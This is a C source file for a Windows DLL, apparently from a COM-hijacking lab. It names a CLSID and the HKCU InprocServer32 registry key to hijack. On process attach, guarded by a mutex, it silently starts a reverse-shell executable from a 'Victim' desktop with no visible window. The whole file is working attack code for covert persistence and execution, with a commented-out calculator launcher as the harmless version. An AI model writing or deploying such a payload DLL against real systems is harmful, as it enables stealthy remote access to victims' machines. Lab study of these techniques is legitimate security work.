#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <tlhelp32.h>
#include "pch.h"

#define DllExport __declspec(dllexport)

// {00020424-0000-0000-C000-000000000046} used this one
//HKCU\Software\Classes\CLSID\{00020424-0000-0000-C000-000000000046}\InprocServer32

/*
DllExport void __stdcall SpawnCalc(void)
{
	WinExec("calc", 0);
}
*/

BOOL MutexOps()
{

	HANDLE hMutex = CreateMutexA(NULL, TRUE, "Local\\COM_HIJACK_LAB_MUTEX_660B90C8");
	if (GetLastError() == ERROR_ALREADY_EXISTS) {
		CloseHandle(hMutex);
		return 1;
	}

	return 0;
}

int SpawnConnectProc() {

	STARTUPINFOA si;
	PROCESS_INFORMATION pi;

	memset(&si, 0, sizeof(si));
	si.cb = sizeof(si);
	CreateProcessA("C:\\Users\\Victim\\Desktop\\rev_shell.exe", NULL, NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
	WaitForSingleObject(pi.hProcess, 0);

	CloseHandle(pi.hProcess);
	CloseHandle(pi.hThread);
	return 0;


}

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpReserved)
{
	switch (fdwReason)
	{
	case DLL_PROCESS_ATTACH:
		//printf("[+] Process Attached\n");
		// if Calculator.exe is not running, then launch it
		if (MutexOps() == 0)
		{

			//SpawnCalc();
			SpawnConnectProc();
		}
		//printf("[+] Function in DLL was executed\n");
		break;
	case DLL_THREAD_ATTACH:
	case DLL_PROCESS_DETACH:
	case DLL_THREAD_DETACH:
		break;
	}

	return 1;
}